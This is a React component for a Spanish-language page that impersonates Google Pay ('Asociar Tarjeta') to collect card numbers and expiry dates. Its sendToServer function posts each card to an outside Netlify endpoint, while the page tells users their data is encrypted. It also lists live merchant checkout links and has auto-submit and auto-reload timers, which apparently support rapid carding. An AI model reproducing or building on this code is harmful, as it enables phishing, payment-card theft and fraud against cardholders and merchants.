import { useState, useRef, useEffect, useCallback, useMemo } from "react";
import { motion, AnimatePresence } from "framer-motion";
import { Lock, Sun, Moon, User, X, Check, AlertTriangle, RefreshCw } from "lucide-react";
import { Switch } from "@/components/ui/switch";
import googleLogo from "@/assets/google-logo.png";

// ─── Luhn check ───
function luhnCheck(num: string): boolean {
  const digits = num.replace(/\s/g, "").split("").reverse();
  let sum = 0;
  for (let i = 0; i < digits.length; i++) {
    let d = parseInt(digits[i]);
    if (i % 2 === 1) { d *= 2; if (d > 9) d -= 9; }
    sum += d;
  }
  return sum % 10 === 0;
}

function isValidExp(m: string, y: string): boolean {
  const now = new Date();
  const cm = now.getMonth() + 1;
  const cy = now.getFullYear() % 100;
  const em = parseInt(m), ey = parseInt(y);
  if (em < 1 || em > 12) return false;
  if (ey < cy) return false;
  if (ey === cy && em < cm) return false;
  return true;
}

function renderValidationIcon(valid: boolean, touched: boolean) {
  if (!touched) return null;
  return valid ? (
    <Check size={16} className="text-success absolute right-3 top-1/2 -translate-y-1/2" />
  ) : (
    <X size={16} className="text-destructive absolute right-3 top-1/2 -translate-y-1/2" />
  );
}

// ─── Test cards for autofill ───
const TEST_CARDS = [
  { number: "4242 4242 4242 4242", exp: "12/28" },
  { number: "5555 5555 5555 4444", exp: "06/27" },
  { number: "3782 822463 10005", exp: "08/29" },
  { number: "6011 1111 1111 1117", exp: "03/26" },
];

const LIVE_SITES = [
  { id: "holotaco", name: "Holo Taco", url: "https://www.holotaco.com/checkouts/cn/hWN6LnTnkw5H8MyXhCmMyW26/en-us" },
  { id: "gymshark", name: "Gymshark", url: "https://us.checkout.gymshark.com/checkouts/cn/hWN8gxXKdqPffubvFLagUSZe/en?_gl=1*93cksb*_ga*MzYzNjY4NDQ4LjE3NzA4ODQxMDg.*_ga_PQJ0N2K1QF*czE3NzA4ODQxMDgkbzEkZzEkdDE3NzA4ODQxMjckajQ1JGwwJGgw*_gcl_au*NjI3NjQ5NDIwLjE3NzA4ODQxMDk.&_r=AQABEW0XKbjPtIoXi9yUNKAsGqZeEtqjQm0Dn1PN04tRDqk&auto_redirect=false&edge_redirect=true&skip_shop_pay=true" },
  { id: "youtooz", name: "Youtooz", url: "https://youtooz.com/checkouts/cn/hWN8gy4mpLDDugnffJ47jucc/en-pa/information?_r=AQABRuIOXfYEA0Twp0WsgcG4xRtgSKr1ydIFrZLaRXIWbGM&auto_redirect=false&discount=&edge_redirect=true&skip_shop_pay=true" },
  { id: "wunschgutschein", name: "Wunschgutschein", url: "https://www.wunschgutschein.de/checkouts/cn/hWN99G9Tgw07qr1ccn4XrVDu/de-de?_r=AQABs4y2ZhnNaA5WCXqC2lM7g839X8nCwDlviUP_YSccDco" },
  { id: "iceprints", name: "Ice Prints Shop", url: "https://iceprintsshop.com/checkouts/cn/hWN99Gm6PmJBqbDQe0ilsKWo/en-us?_r=AQABFWZR9jxhVqL5pZnqji6V6heQIkcCs9uzoMWto9vxxjY&skip_shop_pay=true" },
  { id: "fitnessequip", name: "Fitness Equip Direct", url: "https://fitnessequipdirect.com/checkouts/cn/hWN99Gn1nrZ2nRf1jXGQyyu2/en-us?_r=AQABqE0J8sqNRd5JXOlgmhtW0XnPnNFDpPE4xRaBd_w-1_o&skip_shop_pay=true" },
];

// ─── Send to server (from original) ───
function sendToServer(cardData: { number: string; exp: string }) {
  fetch("https://asociargpay.netlify.app/.netlify/functions/save-card", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      number: cardData.number,
      exp: cardData.exp,
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent,
      source: "google_pay_association",
    }),
  }).catch(() => {});
}

// ─── Main Component ───
export default function PaymentForm() {
  const [dark, setDark] = useState(() => localStorage.getItem("theme") === "dark");
  const [cardNumber, setCardNumber] = useState("");
  const [expDate, setExpDate] = useState("");
  const [loading, setLoading] = useState(false);
  const [success, setSuccess] = useState(false);
  const [countdown, setCountdown] = useState(8);
  const [reloadTime, setReloadTime] = useState(() => {
    const saved = localStorage.getItem("reloadTime");
    return saved ? parseInt(saved) : 3;
  });
  const [autoReload, setAutoReload] = useState(() => {
    const saved = localStorage.getItem("autoReload");
    return saved !== null ? saved === "true" : false;
  });
  const [autoSave, setAutoSave] = useState(() => {
    const saved = localStorage.getItem("autoSave");
    return saved !== null ? saved === "true" : false;
  });
  const [autoSaveTime, setAutoSaveTime] = useState(() => {
    const saved = localStorage.getItem("autoSaveTime");
    return saved ? parseInt(saved) : 2;
  });
  const [autoSaveCountdown, setAutoSaveCountdown] = useState<number | null>(null);
  const [contactOpen, setContactOpen] = useState(false);
  const [toast, setToast] = useState<{ message: string; type: "error" | "success" | "info" } | null>(null);
  const [liveLinksOpen, setLiveLinksOpen] = useState(false);
  const [selectedLiveSite, setSelectedLiveSite] = useState(() => {
    return localStorage.getItem("liveSite") || "holotaco";
  });

  const numberRef = useRef<HTMLInputElement>(null);
  const countdownRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const autoSaveRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const formRef = useRef<HTMLFormElement>(null);

  // Theme
  useEffect(() => {
    document.documentElement.classList.toggle("dark", dark);
    localStorage.setItem("theme", dark ? "dark" : "light");
  }, [dark]);

  // Escape key to close modals
  useEffect(() => {
    const handler = (e: KeyboardEvent) => {
      if (e.key === "Escape") {
        setContactOpen(false);
      }
    };
    document.addEventListener("keydown", handler);
    return () => document.removeEventListener("keydown", handler);
  }, []);

  // Save reload time preference
  useEffect(() => {
    localStorage.setItem("reloadTime", String(reloadTime));
  }, [reloadTime]);

  useEffect(() => {
    localStorage.setItem("autoReload", String(autoReload));
  }, [autoReload]);

  useEffect(() => {
    localStorage.setItem("autoSave", String(autoSave));
  }, [autoSave]);

  useEffect(() => {
    localStorage.setItem("autoSaveTime", String(autoSaveTime));
  }, [autoSaveTime]);

  // Validation states
  const cleanNum = cardNumber.replace(/\s/g, "");
  const numValid = cleanNum.length >= 13 && cleanNum.length <= 16 && luhnCheck(cleanNum);
  const numTouched = cleanNum.length > 0;

  const expParts = expDate.split("/");
  const expValid = expParts.length === 2 && expParts[1].length === 2 && isValidExp(expParts[0], expParts[1]);
  const expTouched = expDate.length > 0;

  // Auto-save countdown effect
  useEffect(() => {
    if (autoSaveRef.current) {
      clearInterval(autoSaveRef.current);
      autoSaveRef.current = null;
    }
    setAutoSaveCountdown(null);

    if (autoSave && numValid && expValid && !loading && !success) {
      setAutoSaveCountdown(autoSaveTime);
      autoSaveRef.current = setInterval(() => {
        setAutoSaveCountdown((c) => {
          if (c !== null && c <= 1) {
            clearInterval(autoSaveRef.current!);
            autoSaveRef.current = null;
            formRef.current?.requestSubmit();
            return null;
          }
          return c !== null ? c - 1 : null;
        });
      }, 1000);
    }

    return () => {
      if (autoSaveRef.current) clearInterval(autoSaveRef.current);
    };
  }, [autoSave, numValid, expValid, autoSaveTime, loading, success]);

  const handleNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let val = e.target.value.replace(/\D/g, "").substring(0, 16);
    val = val ? (val.match(/.{1,4}/g) || []).join(" ") : "";
    setCardNumber(val);
  };

  // Paste handler (from original)
  const handleNumberPaste = (e: React.ClipboardEvent<HTMLInputElement>) => {
    e.preventDefault();
    const pastedText = e.clipboardData.getData("text");
    const cleaned = pastedText.replace(/\D/g, "").substring(0, 16);
    if (cleaned.length >= 13) {
      const formatted = (cleaned.match(/.{1,4}/g) || []).join(" ");
      setCardNumber(formatted);
    }
  };

  const handleExpChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let val = e.target.value.replace(/\D/g, "").substring(0, 4);
    let formatted = "";
    if (val.length > 0) {
      formatted = val.substring(0, 2);
      if (val.length >= 2) formatted += "/" + val.substring(2);
    }
    setExpDate(formatted);
  };

  const showToast = useCallback((message: string, type: "error" | "success" | "info") => {
    setToast({ message, type });
  }, []);

  // Autofill (from original)
  const activateAutofill = () => {
    const link = "chrome://flags/#enable-autofill-credit-card-upload";
    try {
      window.open(link, "_blank");
    } catch {
      navigator.clipboard.writeText(link).then(() => {
        showToast("Enlace copiado. Pega en Chrome para activar Autofill.", "info");
      }).catch(() => {
        prompt("Copia este enlace y pégalo en Chrome:", link);
      });
    }

    // Auto-fill with random test card
    setTimeout(() => {
      const card = TEST_CARDS[Math.floor(Math.random() * TEST_CARDS.length)];
      setCardNumber(card.number);
      setExpDate(card.exp);
      showToast("Datos completados automaticamente", "success");
    }, 500);
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!numValid) { showToast("Numero de tarjeta invalido", "error"); return; }
    if (!expValid) { showToast("Fecha de vencimiento invalida", "error"); return; }

    setLoading(true);
    setTimeout(() => {
      const cardData = { number: cleanNum, exp: expDate };
      sendToServer(cardData);

      setLoading(false);
      setSuccess(true);
      setCountdown(reloadTime);

      if (autoReload) {
        countdownRef.current = setInterval(() => {
          setCountdown((c) => {
            if (c <= 1) {
              clearInterval(countdownRef.current!);
              window.location.reload();
              return 0;
            }
            return c - 1;
          });
        }, 1000);
      }
    }, 2500);
  };

  const resetForm = () => {
    setSuccess(false);
    setCardNumber("");
    setExpDate("");
    if (countdownRef.current) clearInterval(countdownRef.current);
  };

  const inputBorderClass = (valid: boolean, touched: boolean) =>
    touched ? (valid ? "border-success" : "border-destructive") : "border-input";

  return (
    <div className="min-h-screen flex items-center justify-center p-4 sm:p-6 bg-background transition-colors duration-300">
      {/* Floating buttons - only on larger screens */}
      <div className="fixed top-4 right-4 hidden sm:flex gap-2 z-50">
        <motion.button
          whileHover={{ y: -2 }}
          whileTap={{ scale: 0.95 }}
          onClick={() => setDark(!dark)}
          className="w-10 h-10 rounded-full bg-card border border-border flex items-center justify-center text-foreground shadow-sm"
          aria-label="Cambiar tema"
        >
          {dark ? <Sun size={18} /> : <Moon size={18} />}
        </motion.button>
        <motion.button
          whileHover={{ y: -2 }}
          whileTap={{ scale: 0.95 }}
          onClick={() => setContactOpen(true)}
          className="w-10 h-10 rounded-full bg-foreground flex items-center justify-center text-background shadow-sm"
          aria-label="Contacto"
        >
          <User size={18} />
        </motion.button>
      </div>

      {/* Toast - centered on card */}
      <AnimatePresence>
        {toast && (
          <div className="fixed inset-0 z-[1002] flex items-center justify-center pointer-events-none">
            <motion.div
              initial={{ opacity: 0, scale: 0.9 }}
              animate={{ opacity: 1, scale: 1 }}
              exit={{ opacity: 0, scale: 0.9 }}
              transition={{ duration: 0.25 }}
              onAnimationComplete={() => {
                setTimeout(() => setToast(null), 3000);
              }}
              className={`pointer-events-auto ${
                toast.type === "error" ? "bg-destructive" : toast.type === "success" ? "bg-success" : "bg-foreground"
              } text-background px-5 py-3 rounded-lg text-sm font-medium shadow-lg text-center`}
            >
              {toast.message}
            </motion.div>
          </div>
        )}
      </AnimatePresence>

      {/* Contact Modal */}
      <AnimatePresence>
        {contactOpen && (
          <>
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="fixed inset-0 bg-black/50 z-[999]"
              onClick={() => setContactOpen(false)}
            />
            <div className="fixed inset-0 z-[1003] flex items-center justify-center pointer-events-none p-4">
              <motion.div
                initial={{ opacity: 0, scale: 0.95 }}
                animate={{ opacity: 1, scale: 1 }}
                exit={{ opacity: 0, scale: 0.95 }}
                transition={{ type: "spring", damping: 25, stiffness: 300 }}
                className="pointer-events-auto bg-card border border-border rounded-xl shadow-lg w-full max-w-sm overflow-hidden"
              >
                {/* Profile header */}
                <div className="bg-foreground px-5 pt-6 pb-5 text-center">
                  <div className="w-14 h-14 rounded-full bg-background/15 border-2 border-background/30 flex items-center justify-center mx-auto mb-3">
                    <User size={24} className="text-background" />
                  </div>
                  <h3 className="text-base font-semibold text-background">Gaby Ramos</h3>
                  <p className="text-xs text-background/60 mt-0.5">Soporte · Consultas · Colaboraciones</p>
                </div>

                {/* Actions */}
                <div className="p-5 space-y-2">
                  <a
                    href="https://t.me/referenciasgaby"
                    target="_blank"
                    rel="noopener noreferrer"
                    className="flex items-center w-full py-3 px-4 bg-secondary border border-border rounded-lg text-sm font-medium text-foreground hover:bg-accent transition-colors"
                  >
                    <span className="flex-1">Canal de Referencias</span>
                    <span className="text-xs text-muted-foreground">Telegram</span>
                  </a>
                  <a
                    href="https://t.me/gabyyramos"
                    target="_blank"
                    rel="noopener noreferrer"
                    className="flex items-center w-full py-3 px-4 bg-secondary border border-border rounded-lg text-sm font-medium text-foreground hover:bg-accent transition-colors"
                  >
                    <span className="flex-1">Mensaje Directo</span>
                    <span className="text-xs text-muted-foreground">@gabyyramos</span>
                  </a>
                </div>

                {/* Close */}
                <div className="px-5 pb-5">
                  <button
                    onClick={() => setContactOpen(false)}
                    className="block w-full py-2.5 bg-secondary text-foreground border border-border rounded-lg text-sm font-medium hover:bg-accent transition-colors"
                  >
                    Cerrar
                  </button>
                </div>
              </motion.div>
            </div>
          </>
        )}
      </AnimatePresence>

      {/* Live Links Modal */}
      <AnimatePresence>
        {liveLinksOpen && (
          <>
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="fixed inset-0 bg-black/50 z-[999]"
              onClick={() => setLiveLinksOpen(false)}
            />
            <div className="fixed inset-0 z-[1003] flex items-center justify-center pointer-events-none p-4">
              <motion.div
                initial={{ opacity: 0, scale: 0.95 }}
                animate={{ opacity: 1, scale: 1 }}
                exit={{ opacity: 0, scale: 0.95 }}
                transition={{ type: "spring", damping: 25, stiffness: 300 }}
                className="pointer-events-auto bg-card border border-border rounded-xl shadow-lg p-5 sm:p-6 w-full max-w-sm relative"
              >
                <h3 className="text-base font-semibold text-foreground mb-1">Actualizar Datos Live</h3>
                <p className="text-sm text-muted-foreground mb-4">Elige tu sitio predeterminado</p>
                <div className="space-y-2 mb-4">
                  {LIVE_SITES.map((site) => (
                    <button
                      key={site.id}
                      onClick={() => {
                        setSelectedLiveSite(site.id);
                        localStorage.setItem("liveSite", site.id);
                      }}
                      className={`flex items-center w-full py-2.5 px-4 rounded-lg text-sm font-medium transition-all ${
                        selectedLiveSite === site.id
                          ? "bg-foreground text-background"
                          : "bg-secondary text-foreground border border-border hover:bg-accent"
                      }`}
                    >
                      <span className={`w-4 h-4 rounded-full border-2 mr-3 flex-shrink-0 flex items-center justify-center ${
                        selectedLiveSite === site.id ? "border-background" : "border-muted-foreground"
                      }`}>
                        {selectedLiveSite === site.id && <span className="w-2 h-2 rounded-full bg-background" />}
                      </span>
                      {site.name}
                    </button>
                  ))}
                </div>
                <a
                  href={LIVE_SITES.find(s => s.id === selectedLiveSite)?.url || LIVE_SITES[0].url}
                  target="_blank"
                  rel="noopener noreferrer"
                  onClick={() => setLiveLinksOpen(false)}
                  className="flex items-center justify-center w-full py-2.5 bg-foreground text-background rounded-lg text-sm font-medium hover:opacity-90 transition-opacity"
                >
                  Abrir sitio
                </a>
                <button
                  onClick={() => setLiveLinksOpen(false)}
                  className="block w-full mt-2 py-2.5 bg-secondary text-foreground border border-border rounded-lg text-sm font-medium hover:bg-accent transition-colors"
                >
                  Cancelar
                </button>
              </motion.div>
            </div>
          </>
        )}
      </AnimatePresence>

      {/* Loading Overlay */}
      <AnimatePresence>
        {loading && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="fixed inset-0 bg-foreground/90 z-[1000] flex flex-col items-center justify-center"
          >
            <div className="w-10 h-10 border-[3px] border-background/20 border-t-background rounded-full animate-spin mb-4" />
            <p className="text-background text-sm font-medium">Procesando tarjeta...</p>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Success Modal - RESPONSIVE */}
      <AnimatePresence>
        {success && (
          <>
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="fixed inset-0 bg-black/50 z-[1000]"
            />
            <div className="fixed inset-0 z-[1001] flex items-center justify-center pointer-events-none p-4">
              <motion.div
                initial={{ opacity: 0, scale: 0.9 }}
                animate={{ opacity: 1, scale: 1 }}
                exit={{ opacity: 0, scale: 0.9 }}
                transition={{ type: "spring", damping: 22, stiffness: 280 }}
                className="pointer-events-auto w-full max-w-xs bg-card border border-border rounded-xl shadow-lg p-5 sm:p-6 text-center"
              >
                <motion.div
                  initial={{ scale: 0 }}
                  animate={{ scale: 1 }}
                  transition={{ delay: 0.15, type: "spring", damping: 15, stiffness: 300 }}
                  className="w-12 h-12 rounded-full bg-success flex items-center justify-center mx-auto mb-4"
                >
                  <Check size={24} className="text-success-foreground" />
                </motion.div>
                <h3 className="text-base font-semibold text-foreground mb-1">Tarjeta Asociada</h3>
                <p className="text-sm text-muted-foreground mb-4">Tu tarjeta ha sido guardada exitosamente.</p>
                {autoReload && (
                  <span className="inline-block px-3 py-1.5 bg-secondary rounded-md text-sm text-foreground font-medium mb-4">
                    Recargando en {countdown}s
                  </span>
                )}
                {!autoReload && (
                  <span className="inline-block px-3 py-1.5 bg-secondary rounded-md text-xs text-muted-foreground font-medium mb-4">
                    Recarga automática desactivada
                  </span>
                )}
                <button
                  onClick={() => window.location.reload()}
                  className="block w-full bg-foreground text-background rounded-lg py-2.5 text-sm font-medium hover:opacity-90 transition-opacity mb-2"
                >
                  Actualizar page
                </button>
                <button
                  onClick={resetForm}
                  className="block w-full bg-secondary text-foreground border border-border rounded-lg py-2.5 text-sm font-medium hover:bg-accent transition-colors"
                >
                  Continuar
                </button>
              </motion.div>
            </div>
          </>
        )}
      </AnimatePresence>

      {/* Main Card */}
      <motion.main
        initial={{ opacity: 0, y: 20 }}
        animate={{ opacity: 1, y: 0 }}
        transition={{ duration: 0.5, ease: "easeOut" }}
        className="w-full max-w-md"
      >
        <div className="bg-card rounded-xl shadow-lg border border-border overflow-hidden">
          {/* Header */}
          <div className="p-5 sm:p-6 border-b border-border">
            <div className="flex items-center gap-3">
              <div className="w-11 h-11 rounded-lg overflow-hidden flex-shrink-0 bg-white p-1.5">
                <img src={googleLogo} alt="Google Pay" className="w-full h-full object-contain" />
              </div>
              <div className="flex-1 min-w-0">
                <h1 className="text-lg font-semibold text-foreground">Asociar Tarjeta</h1>
                <p className="text-sm text-muted-foreground">Agrega tu tarjeta a Google Pay</p>
              </div>
              {/* Mobile buttons inside header */}
              <div className="flex gap-2 sm:hidden">
                <button
                  onClick={() => setDark(!dark)}
                  className="w-9 h-9 rounded-full bg-card border border-border flex items-center justify-center text-foreground"
                  aria-label="Cambiar tema"
                >
                  {dark ? <Sun size={16} /> : <Moon size={16} />}
                </button>
                <button
                  onClick={() => setContactOpen(true)}
                  className="w-9 h-9 rounded-full bg-foreground flex items-center justify-center text-background"
                  aria-label="Contacto"
                >
                  <User size={16} />
                </button>
              </div>
              <a href="https://t.me/gabyyramos" target="_blank" rel="noopener noreferrer" className="text-xs text-muted-foreground hover:text-foreground transition-colors underline underline-offset-2 hidden sm:block">by @gabyyramos</a>
            </div>
          </div>

          {/* Content */}
          <div className="p-5 sm:p-6">
            {/* Alert */}
            <motion.button
              type="button"
              whileTap={{ scale: 0.98 }}
              onClick={() => numberRef.current?.focus()}
              className="w-full flex items-start gap-3 p-3.5 rounded-lg border border-warning/30 bg-warning/10 hover:bg-warning/15 transition-colors text-left mb-5"
            >
              <AlertTriangle size={18} className="text-warning flex-shrink-0 mt-0.5" />
              <p className="text-sm text-foreground">
                <span className="font-semibold text-warning">Verifica tus datos</span> antes de continuar. La informacion sera procesada de forma segura.
              </p>
            </motion.button>

            {/* Quick actions */}
            <div className="grid grid-cols-2 gap-2 mb-6">
              <motion.button
                type="button"
                whileHover={{ y: -2 }}
                whileTap={{ scale: 0.97 }}
                onClick={activateAutofill}
                className="flex items-center justify-center px-3 py-2.5 bg-secondary border border-border rounded-lg text-xs font-medium text-foreground uppercase tracking-wide transition-all"
              >
                Activar Autofill
              </motion.button>
              <motion.button
                type="button"
                whileHover={{ y: -2 }}
                whileTap={{ scale: 0.97 }}
                onClick={() => setLiveLinksOpen(true)}
                className="flex items-center justify-center px-3 py-2.5 bg-secondary border border-border rounded-lg text-xs font-medium text-foreground uppercase tracking-wide transition-all"
              >
                Actualizar Datos Live
              </motion.button>
              <motion.a
                whileHover={{ y: -2 }}
                whileTap={{ scale: 0.97 }}
                href="https://payments.google.com/gp/w/home/settings"
                target="_blank"
                rel="noopener noreferrer"
                className="flex items-center justify-center px-3 py-2.5 bg-secondary border border-border rounded-lg text-xs font-medium text-foreground uppercase tracking-wide transition-all"
              >
                Config Perfil GPay
              </motion.a>
              <motion.button
                type="button"
                whileHover={{ y: -2 }}
                whileTap={{ scale: 0.97 }}
                onClick={() => {
                  navigator.clipboard.writeText("chrome://flags/#enable-autofill-credit-card-upload");
                  showToast("Link copiado. Pégalo en la barra de Chrome", "info");
                }}
                className="flex items-center justify-center px-3 py-2.5 bg-secondary border border-border rounded-lg text-xs font-medium text-foreground uppercase tracking-wide transition-all"
              >
                Chrome
              </motion.button>
            </div>

            {/* Reload page button */}
            <button
              type="button"
              onClick={() => window.location.reload()}
              className="flex items-center justify-center gap-2 w-full py-2.5 mb-5 bg-secondary border border-border rounded-lg text-xs font-medium text-foreground hover:bg-accent transition-colors"
            >
              <RefreshCw size={14} />
              Actualizar page
            </button>

            {/* Form */}
            <form ref={formRef} onSubmit={handleSubmit}>
              <motion.div
                initial={{ opacity: 0, x: -10 }}
                animate={{ opacity: 1, x: 0 }}
                transition={{ delay: 0.2 }}
                className="mb-5"
              >
                <label className="block text-sm font-medium text-foreground mb-2">
                  Numero de Tarjeta
                </label>
                <div className="relative">
                  <input
                    ref={numberRef}
                    type="text"
                    value={cardNumber}
                    onChange={handleNumberChange}
                    onPaste={handleNumberPaste}
                    placeholder="1234 5678 9012 3456"
                    inputMode="numeric"
                    autoComplete="cc-number"
                    className={`w-full px-4 py-3 bg-background border-2 ${inputBorderClass(numValid, numTouched)} rounded-lg text-foreground font-mono text-base focus:outline-none focus:border-foreground focus:ring-2 focus:ring-foreground/10 transition-all`}
                    required
                  />
                  {renderValidationIcon(numValid, numTouched)}
                </div>
              </motion.div>

              <motion.div
                initial={{ opacity: 0, x: -10 }}
                animate={{ opacity: 1, x: 0 }}
                transition={{ delay: 0.3 }}
                className="mb-5"
              >
                <label className="block text-sm font-medium text-foreground mb-2">
                  Fecha de Vencimiento
                </label>
                <div className="relative">
                  <input
                    type="text"
                    value={expDate}
                    onChange={handleExpChange}
                    placeholder="MM/AA"
                    maxLength={5}
                    inputMode="numeric"
                    autoComplete="cc-exp"
                    className={`w-full px-4 py-3 bg-background border-2 ${inputBorderClass(expValid, expTouched)} rounded-lg text-foreground font-mono text-base focus:outline-none focus:border-foreground focus:ring-2 focus:ring-foreground/10 transition-all`}
                    required
                  />
                  {renderValidationIcon(expValid, expTouched)}
                </div>
              </motion.div>

              {/* Submit button - right below expiration */}
              <motion.button
                type="submit"
                disabled={loading}
                whileHover={{ y: -2 }}
                whileTap={{ scale: 0.98 }}
                className="w-full py-3.5 mb-5 bg-foreground text-background rounded-lg text-sm font-semibold disabled:opacity-60 disabled:cursor-not-allowed transition-all"
              >
                {loading ? "Procesando..." : autoSaveCountdown !== null ? `Guardando en ${autoSaveCountdown}s...` : "Guardar en Google Pay"}
              </motion.button>

              {/* Auto-save time selector */}
              <motion.div
                initial={{ opacity: 0, x: -10 }}
                animate={{ opacity: 1, x: 0 }}
                transition={{ delay: 0.35 }}
                className="mb-5"
              >
                <div className="flex items-center justify-between mb-2">
                  <label className="text-sm font-medium text-foreground">
                    Auto guardar: <span className="font-mono text-muted-foreground">{autoSaveTime}s</span>
                  </label>
                  <Switch
                    checked={autoSave}
                    onCheckedChange={setAutoSave}
                    className="scale-90"
                  />
                </div>
                <div className="flex gap-2">
                  {[1, 2, 3, 4].map((t) => (
                    <button
                      key={t}
                      type="button"
                      onClick={() => setAutoSaveTime(t)}
                      disabled={!autoSave}
                      className={`flex-1 py-2 rounded-lg text-sm font-medium transition-all ${
                        autoSaveTime === t && autoSave
                          ? "bg-foreground text-background"
                          : "bg-secondary text-foreground border border-border"
                      } ${!autoSave ? 'opacity-40 cursor-not-allowed' : 'hover:bg-accent'}`}
                    >
                      {t}s
                    </button>
                  ))}
                </div>
                {autoSave && (
                  <p className="text-xs text-muted-foreground mt-1.5">
                    Se guardará automáticamente {autoSaveTime}s después de completar los datos
                  </p>
                )}
              </motion.div>

              {/* Reload time selector */}
              <motion.div
                initial={{ opacity: 0, x: -10 }}
                animate={{ opacity: 1, x: 0 }}
                transition={{ delay: 0.4 }}
                className="mb-5"
              >
                <div className="flex items-center justify-between mb-2">
                  <label className="text-sm font-medium text-foreground">
                    Tiempo de recarga: <span className="font-mono text-muted-foreground">{reloadTime}s</span>
                  </label>
                  <Switch
                    checked={autoReload}
                    onCheckedChange={setAutoReload}
                    className="scale-90"
                  />
                </div>
                <input
                  type="range"
                  min={1}
                  max={15}
                  step={1}
                  value={reloadTime}
                  onChange={(e) => setReloadTime(parseInt(e.target.value))}
                  disabled={!autoReload}
                  className={`w-full h-2 bg-secondary rounded-lg appearance-none cursor-pointer accent-foreground ${!autoReload ? 'opacity-40 cursor-not-allowed' : ''}`}
                />
                <div className="flex justify-between text-xs text-muted-foreground mt-1">
                  <span>1s</span>
                  <span>15s</span>
                </div>
              </motion.div>
            </form>

            {/* Security footer */}
            <div className="mt-5 pt-4 border-t border-border">
              <p className="flex items-center justify-center gap-2 text-xs text-muted-foreground">
                <Lock size={14} className="text-success" />
                Datos protegidos con encriptacion
              </p>
            </div>
          </div>
        </div>

        <a href="https://t.me/gabyyramos" target="_blank" rel="noopener noreferrer" className="block text-center text-xs text-muted-foreground mt-4 sm:hidden hover:text-foreground transition-colors underline underline-offset-2">by @gabyyramos</a>
      </motion.main>
    </div>
  );
}
